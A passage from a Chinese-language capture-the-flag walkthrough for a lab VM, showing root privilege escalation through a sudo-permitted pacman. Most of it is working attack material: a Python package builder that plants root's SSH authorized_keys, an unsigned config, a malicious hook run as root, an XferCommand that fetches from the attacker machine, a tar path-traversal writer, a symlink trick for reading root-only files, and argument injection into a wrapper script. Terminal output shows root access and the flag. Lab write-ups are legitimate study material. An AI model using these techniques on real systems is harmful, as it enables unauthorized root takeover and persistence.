这个 Alpine 里的 pacman 是第三方打包的，`SCRIPTLET_SHELL` 被编成了 `/usr/bin/bash`，而 Alpine 的 bash 在 `/bin/bash`：

```bash
nextuser@SillyTavern:~$ ls -l /bin/bash /usr/bin/bash
-rwxr-xr-x    1 root     root       789472 Jan 25  2026 /bin/bash
ls: /usr/bin/bash: No such file or directory
```

于是 `.INSTALL` 的 `post_install` 会报：

```text
call to execv failed (No such file or directory)
error: command failed to execute correctly
```

> **踩坑记录 4**：这是打包错误，但它只影响「脚本执行」，**不影响文件释放**。所以最稳的利用不是 `.INSTALL`，而是「往包里塞文件」。这反而是更好的选择：确定性高，不依赖 `/bin/sh`、不依赖 hook、不依赖网络。

## 6.3 包构造

准备一个「包内容目录」，把要落盘的文件放进去。这里直接复用第 3 步拿到的 `stuser` 公钥——这样装完就能用同一把私钥登 root。

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ mkdir -p stage/root/.ssh stage/usr/bin
└─$ ssh-keygen -y -f stuser.key > stage/root/.ssh/authorized_keys
└─$ chmod 600 stage/root/.ssh/authorized_keys
└─$ printf '#!/bin/sh\necho ok\n' > stage/usr/bin/ok && chmod 755 stage/usr/bin/ok
```

打包脚本（生成 `.PKGINFO` + `.MTREE`，按原样打包文件/目录/软链接，属主统一 `root:root`）：

```python
#!/usr/bin/env python3
"""mkpkg.py <stage目录> <输出.pkg.tar> <包名>"""
import os, sys, io, gzip, hashlib, tarfile

stage, out, name = sys.argv[1], sys.argv[2], sys.argv[3]

def walk(root):
    for dp, dns, fns in os.walk(root, followlinks=False):
        dns.sort(); fns.sort()
        for d in list(dns):
            p = os.path.join(dp, d)
            if os.path.islink(p):
                yield os.path.relpath(p, root), p, 'link'
                dns.remove(d)
        for d in dns:
            yield os.path.relpath(os.path.join(dp, d), root), os.path.join(dp, d), 'dir'
        for f in fns:
            p = os.path.join(dp, f)
            yield os.path.relpath(p, root), p, 'link' if os.path.islink(p) else 'file'

entries = list(walk(stage))
size = sum(os.path.getsize(p) for _, p, t in entries if t == 'file')

pkginfo = f"""pkgname = {name}
pkgbase = {name}
pkgver = 1.0-1
pkgdesc = test package
url = http://localhost
builddate = 1795000000
packager = audit
size = {size}
arch = x86_64

"""

mtree = ['#mtree']
for rel, p, t in entries:
    st = os.stat(p, follow_symlinks=False)
    base = f"./{rel} uid=0 gid=0"
    if t == 'dir':
        mtree.append(f"{base} type=dir mode={oct(st.st_mode & 0o7777)[2:]}")
    elif t == 'link':
        mtree.append(f"{base} type=link link={os.readlink(p)} mode=777")
    else:
        h = hashlib.sha256(open(p, 'rb').read()).hexdigest()
        mtree.append(f"{base} type=file mode={oct(st.st_mode & 0o7777)[2:]} size={st.st_size} "
                     f"time={int(st.st_mtime)}.0 sha256digest={h}")
gz = gzip.compress(('\n'.join(mtree) + '\n').encode(), mtime=0)

def ti(n, data=None, mode=0o644, typ=tarfile.REGTYPE, link=''):
    x = tarfile.TarInfo(n)
    x.type = typ; x.mode = mode; x.mtime = 1795000000
    x.uid = x.gid = 0; x.uname = x.gname = 'root'
    x.linkname = link; x.size = len(data) if data is not None else 0
    return x, (io.BytesIO(data) if data is not None else None)

with tarfile.open(out, 'w', format=tarfile.GNU_FORMAT) as t:
    for n, d in [('.PKGINFO', pkginfo.encode()), ('.MTREE', gz)]:
        a, b = ti(n, d); t.addfile(a, b)
    for rel, p, k in entries:
        st = os.stat(p, follow_symlinks=False)
        if k == 'dir':
            a, _ = ti(rel, mode=st.st_mode & 0o7777, typ=tarfile.DIRTYPE); t.addfile(a)
        elif k == 'link':
            a, _ = ti(rel, mode=0o777, typ=tarfile.SYMTYPE, link=os.readlink(p)); t.addfile(a)
        else:
            a, _ = ti(rel, mode=st.st_mode & 0o7777)
            a.size = st.st_size
            with open(p, 'rb') as fh:
                t.addfile(a, fh)
print(f"[+] {out} ({os.path.getsize(out)} bytes, {len(entries)} entries)")
```

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ python3 mkpkg.py stage pacroot-1.0-1-x86_64.pkg.tar pacroot
[+] pacroot-1.0-1-x86_64.pkg.tar (10240 bytes, 6 entries)
└─$ tar -tvf pacroot-1.0-1-x86_64.pkg.tar
-rw-r--r-- root/root       163 .PKGINFO
-rw-r--r-- root/root       242 .MTREE
drwxr-xr-x root/root         0 root/
drwxr-xr-x root/root         0 usr/
drwxr-xr-x root/root         0 root/.ssh/
-rw------- root/root       742 root/.ssh/authorized_keys
drwxr-xr-x root/root         0 usr/bin/
-rwxr-xr-x root/root        18 usr/bin/ok
```

再准备一个「免签名」的 pacman 配置：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ cat > pacman.conf <<'EOF'
[options]
HoldPkg = pacman glibc
Architecture = auto
SigLevel = Never
DBPath = /var/lib/pacman/
CacheDir = /var/cache/pacman/pkg/
LogFile = /var/log/pacman.log
EOF
```

> 如果只想验证「不签名真的能装」，把 `SigLevel = Never` 去掉再装一次，会看到
> `error: package missing required signature`——这就是为什么必须自带 `--config`。

## 6.4 安装与验证

上传两个文件到 `stuser` 的 home（`nextuser` 需要能读到）：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ scp -i stuser.key pacman.conf pacroot-1.0-1-x86_64.pkg.tar stuser@192.168.205.149:/home/stuser/
```

以 `nextuser` 身份执行（注意 `--overwrite '*'` 一定要加引号，否则会被 shell 展开）：

```bash
stuser@SillyTavern:~$ su nextuser
Password: N3xt!Lab
nextuser@SillyTavern:/home/stuser$ sudo -n pacman --config /home/stuser/pacman.conf \
    -U --noconfirm --overwrite '*' /home/stuser/pacroot-1.0-1-x86_64.pkg.tar
loading packages...
resolving dependencies...
looking for conflicting packages...

Packages (1) pacroot-1.0-1

Total Installed Size:  0.00 MiB

:: Proceed with installation? [Y/n]
checking keyring...
checking package integrity...
loading package files...
checking for file conflicts...
:: Processing package changes...
installing pacroot...
warning: directory permissions differ on /root/
filesystem: 700  package: 755
```

回到攻击机，用同一把私钥登 root：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ ssh -i stuser.key -o IdentitiesOnly=yes root@192.168.205.149
root@SillyTavern:~# id
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),...

root@SillyTavern:~# cat /root/root.txt
flag{root-QGXdwGg6YK50s80GcmoN7y625J4YqGMf}
```

## 6.5 其他原语

`sudo pacman` 不止 `-U` 一条路。下面每个原语都按「前提 → 准备 → 执行 → 验证」给出完整步骤，全部在本靶机上实测通过。

| 原语  | 需要的子命令              | 是否需上传包 | 结果                |
| ----- | ------------------------- | ------------ | ------------------- |
| 6.5.1 | `-R --hookdir`            | 否           | root 执行 hook      |
| 6.5.2 | `-S` / `-Fy` + `--config` | 否           | root 执行下载命令   |
| 6.5.3 | `-U --root`               | 是           | 写出 `--root` 之外  |
| 6.5.4 | `-Qc --dbpath`            | 否           | 任意文件读          |
| 6.5.5 | wrapper + 参数            | 视情况       | root 执行（条件性） |

### 6.5.1 `-R` + `--hookdir`

**前提**：机上存在任意一个已安装包；`/tmp` 可写。**不需要上传带 payload 的包**。没有现成包就先装一个空的（用 6.3 的 `mkpkg.py`）：

```bash
mkdir -p /tmp/dummy/usr/bin && echo x > /tmp/dummy/usr/bin/hookdummy
python3 mkpkg.py /tmp/dummy hookdummy-1.0-1-x86_64.pkg.tar hookdummy
scp -i stuser.key hookdummy-1.0-1-x86_64.pkg.tar stuser@192.168.205.149:/home/stuser/
```

```bash
# 靶机，nextuser 身份
sudo -n pacman -U --config /home/stuser/pacman.conf --noconfirm /home/stuser/hookdummy-1.0-1-x86_64.pkg.tar
```

**准备 hook**（以 `nextuser` 身份即可，`/tmp` 世界可写）：

```bash
mkdir -p /tmp/h
cat > /tmp/h/pwn.hook <<'EOF'
[Trigger]
Operation = Remove
Type = Package
Target = *

[Action]
Description = pwn
When = PostTransaction
Exec = /tmp/h/payload.sh
EOF

cat > /tmp/h/payload.sh <<'EOF'
#!/bin/sh
id > /root/HOOK_PROOF
cat /etc/hostname >> /root/HOOK_PROOF
EOF

chmod 755 /tmp/h/pwn.hook /tmp/h/payload.sh
```

**执行**：

```bash
sudo -n pacman -R --hookdir=/tmp/h --noconfirm hookdummy
```

**实测输出**：

```text
Packages (1) hookdummy-1.0-1

Total Removed Size:  0.00 MiB

:: Do you want to remove these packages? [Y/n]
:: Processing package changes...
removing hookdummy...
:: Running post-transaction hooks...
(1/1) pwn
```

**验证**（`nextuser` 的 sudo 只放行 pacman，所以用 6.4 拿到的 root key 读）：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ ssh -i stuser.key root@192.168.205.149 'cat /root/HOOK_PROOF'
```

```text
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),...
SillyTavern
```

**要点**：

- `Operation = Remove` 就够，不必用 `Install`；`Target = *` 匹配所有包，也可以写具体包名。
- hook 文件必须以 `.hook` 结尾，pacman 只读 `--hookdir` 下的 `*.hook`。
- `Exec` 在 `handle->root` 里执行；`root=/` 时就是主机。
- 因为不需要包文件，这条在「上传被拦截」或「sudoers 只放行 `-R`」的场景里最好用。

### 6.5.2 `-S` / `-Fy` + `XferCommand`

**前提**：能指定 `--config`，并且靶机能访问攻击机的 HTTP。

**原理**：`[options]` 里的 `XferCommand = <cmd> %u %o`，pacman 每次下载都会以 root `exec` 这条命令，`%u` 是 URL、`%o` 是输出文件。

**步骤 1（攻击机）**：造一个能被解析的仓库库文件（`<repo>.db` 与 `<repo>.files` 都是 gzip tar，里面是每个包的 `desc` / `files`）。

```bash
mkdir -p /tmp/repo && cd /tmp/repo
python3 - <<'PY'
import tarfile, io

desc = b"""%NAME%
evil
%VERSION%
1.0-1
%BASE%
evil
%DESC%
x
%CSIZE%
1
%ISIZE%
1
%ARCH%
x86_64
%BUILDDATE%
1795000000
%PACKAGER%
x
"""
files = b"%FILES%\n\n"

for fn in ('evil.db', 'evil.db.tar.gz'):
    with tarfile.open(fn, 'w:gz') as t:
        ti = tarfile.TarInfo('evil-1.0-1/desc'); ti.size = len(desc); ti.mtime = 1795000000
        t.addfile(ti, io.BytesIO(desc))

for fn in ('evil.files', 'evil.files.tar.gz'):
    with tarfile.open(fn, 'w:gz') as t:
        ti = tarfile.TarInfo('evil-1.0-1/files'); ti.size = len(files); ti.mtime = 1795000000
        t.addfile(ti, io.BytesIO(files))
PY
python3 -m http.server 8080 --directory /tmp/repo
```

**步骤 2（靶机）**：写 XferCommand 脚本和配置。

```bash
mkdir -p /tmp/x /tmp/xdb

cat > /tmp/x/xfer.sh <<'EOF'
#!/bin/sh
id > /root/XFER_PROOF
echo "url=$1 out=$2" >> /root/XFER_PROOF
/usr/bin/curl -s -o "$2" "$1"
EOF
chmod 755 /tmp/x/xfer.sh

cat > /tmp/x/repo.conf <<'EOF'
[options]
SigLevel = Never
DBPath = /tmp/xdb
XferCommand = /tmp/x/xfer.sh %u %o

[evil]
Server = http://192.168.205.128:8080
EOF
```

**步骤 3**：执行。

```bash
sudo -n pacman -Sy --config /tmp/x/repo.conf
# 或：sudo -n pacman -Fy --config /tmp/x/repo.conf
```

**实测输出**（用 root key 读 `/root/XFER_PROOF`）：

```bash
└─$ ssh -i stuser.key root@192.168.205.149 'cat /root/XFER_PROOF'
```

```text
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),...
url=http://192.168.205.128:8080/evil.db out=/tmp/xdb/sync/evil.db.part
```

`-Fy` 触发的是 files 库：

```text
url=http://192.168.205.128:8080/evil.files out=/tmp/xdb/sync/evil.files.part
```

**要点**：

- `XferCommand` 按空格切分后 `execv`，路径不能含空格；`%u`/`%o` 原样替换。
- 即使后续下载/校验失败，命令也已经以 root 跑过了；脚本里补一次 `curl` 只是让 pacman 不报错。
- `DBPath` 目录必须先存在（`/tmp/xdb`），否则 `failed to resolve path`。
- 只有 `http(s)://` 这类外部 URL 才会走 `XferCommand`；`file://` 是内部处理。

### 6.5.3 `--root` 路径穿越

**前提**：能指定 `--root`。

**原理**：`add.c:216` 的 `snprintf("%s%s", handle->root, entryname)` 不做归一化。`--root /tmp/fakeroot` 时，成员名 `usr/../../../../root/x` 会被内核解析成 `/root/x`，直接写到 `--root` 之外。

**步骤 1（攻击机）**：用 Python 直接写成员名（`tar` 命令会清洗 `..`，不能用）。

```python
#!/usr/bin/env python3
# mktrav.py <out.tar> <pkgname> <entry>=<src> ...
import sys, io, os, tarfile

out, name = sys.argv[1], sys.argv[2]
pkginfo = f"""pkgname = {name}
pkgbase = {name}
pkgver = 1.0-1
pkgdesc = x
url = u
builddate = 1795000000
packager = x
size = 1
arch = x86_64

"""

with tarfile.open(out, 'w', format=tarfile.GNU_FORMAT) as t:
    d = pkginfo.encode()
    ti = tarfile.TarInfo('.PKGINFO'); ti.size = len(d); ti.mtime = 1795000000; ti.mode = 0o644
    ti.uid = ti.gid = 0; ti.uname = ti.gname = 'root'
    t.addfile(ti, io.BytesIO(d))

    for spec in sys.argv[3:]:
        entry, src = spec.split('=', 1)
        data = open(src, 'rb').read()
        ti = tarfile.TarInfo(entry); ti.size = len(data); ti.mtime = 1795000000; ti.mode = 0o644
        ti.uid = ti.gid = 0; ti.uname = ti.gname = 'root'
        t.addfile(ti, io.BytesIO(data))
        print('entry:', entry)

print('[+]', out, os.path.getsize(out))
```

```bash
echo ESCAPED > payload.txt
python3 mktrav.py trav-1.0-1-x86_64.pkg.tar travpkg \
  'usr/../../../../root/root_escape_proof=payload.txt'
```

**步骤 2（靶机）**：建一个空 `--root` 并安装。

```bash
mkdir -p /tmp/fakeroot/var/lib/pacman /tmp/fakeroot/var/cache/pacman/pkg

sudo -n pacman -U --root /tmp/fakeroot \
  --dbpath /tmp/fakeroot/var/lib/pacman \
  --cachedir /tmp/fakeroot/var/cache/pacman/pkg \
  --config /home/stuser/pacman.conf \
  --noconfirm --overwrite '*' /home/stuser/trav-1.0-1-x86_64.pkg.tar
```

**实测输出**：

```text
checking package integrity...
loading package files...
checking for file conflicts...
:: Processing package changes...
installing travpkg...
```

**验证**：

```bash
┌──(kali㉿kali)-[/home/kali/work/149]
└─$ ssh -i stuser.key root@192.168.205.149 'ls -l /root/root_escape_proof; cat /root/root_escape_proof'
```

```text
-rw-r--r--    1 root     root             8 Nov 18 11:06 /root/root_escape_proof
ESCAPED
```

**要点**：

- `..` 的数量按 `--root` 的深度算：`/tmp/fakeroot` 是 2 层，`usr/../../..` 回到 `/`，再多写一个也无害（内核在根处截断）。
- 成员名不能以 `/` 开头、也不能以 `.` 开头（这两种都会被 `extract_db_file` 当库文件处理），用 `usr/` 开头最稳。
- 不写 `.MTREE` 时，pacman 会退回用 tar 成员名建 filelist（`be_package.c`），所以 `..` 能通过 `alpm_filelist_contains()`。
- 这条等价于「以 root 写任意文件」：把 payload 换成 `root/.ssh/authorized_keys`、`etc/sudoers.d/x` 都是同一套命令。
- 配置里 `DBPath` 写的是绝对路径时，pacman **不会**帮你拼 `--root`，包会记进宿主的库；用 `--dbpath` 显式指到 `--root` 内更干净（上面就是这么写的）。

### 6.5.4 `-Qc` + `--dbpath`（任意文件读）

**前提**：能指定 `--dbpath`；要读 root-only 文件时需要 pacman 以 root 跑（`sudo`）。

**原理**：`alpm_pkg_changelog_open()` → `_cache_changelog_open()` 直接 `fopen(<dbpath>/local/<pkg>/changelog)`，是软链就跟过去。`-Q` 的 `needs_root()` 返回 0，所以不加 sudo 也能跑，只是权限跟着执行者走。

**步骤 1**：造一个最小本地库。

```bash
mkdir -p /tmp/qdb/local/afo-1.0-1
echo 9 > /tmp/qdb/local/ALPM_DB_VERSION
printf '%%NAME%%\nafo\n\n%%VERSION%%\n1.0-1\n\n%%ARCH%%\nx86_64\n' > /tmp/qdb/local/afo-1.0-1/desc
ln -sfn /root/root.txt /tmp/qdb/local/afo-1.0-1/changelog
```

**步骤 2**：读。

```bash
pacman -Qc afo --dbpath /tmp/qdb
sudo -n pacman -Qc afo --dbpath /tmp/qdb
```

**实测输出**：

```text
$ pacman -Qc afo --dbpath /tmp/qdb
error: no changelog available for 'afo'.

$ sudo -n pacman -Qc afo --dbpath /tmp/qdb
Changelog for afo:
flag{root-QGXdwGg6YK50s80GcmoN7y625J4YqGMf}
```

**要点**：

- 最小库只要三样：`local/ALPM_DB_VERSION`、`local/<pkg>/desc`、`local/<pkg>/changelog`。
- 软链名固定是 `changelog`（源码里写死的 `"changelog"`）。
- 不加 sudo 时读不到 root 文件，报 `no changelog available`（`fopen` 失败被当成「没有更新日志」），不是洞坏了。
- 这条适合「只想读、不想落地」；要落地还是 6.5.1 / 6.5.3。

### 6.5.5 包装脚本参数注入

仅当 sudoers 指向的是包装脚本，而不是 pacman 本体：

```sudoers
nextuser ALL=(root) NOPASSWD: /usr/local/bin/sysupdate
```

包装脚本：

```bash
#!/bin/sh
# /usr/local/bin/sysupdate
exec /usr/bin/pacman -Sy $1
```

`$1` 没有加引号，攻击者传一个「像包名」的参数就能注入选项：

```bash
sudo -n /usr/local/bin/sysupdate '--config=/tmp/x/repo.conf'
```

等价于 `pacman -Sy --config=/tmp/x/repo.conf`，接 6.5.2 的 `XferCommand` 即可执行。如果脚本写成 `"$1"`（带引号），这条路不通，改走 6.5.1 或 6.5.3。